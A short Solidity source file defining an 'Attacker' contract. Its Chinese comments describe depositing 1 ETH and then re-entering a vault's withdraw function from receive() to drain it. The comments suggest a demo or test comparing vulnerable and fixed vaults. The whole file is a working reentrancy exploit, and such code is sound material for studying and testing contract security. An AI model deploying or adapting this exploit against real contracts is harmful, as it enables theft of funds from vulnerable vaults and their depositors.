// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

// 重入攻击者：存 1 ETH 后取款，在 receive 里反复二次进入 withdraw。
contract Attacker {
    IVault public vault;

    constructor(IVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) {
            (bool ok, ) = address(vault).call(abi.encodeWithSignature("withdraw()"));
            ok; // 忽略结果，避免修复版回滚
        }
    }
}
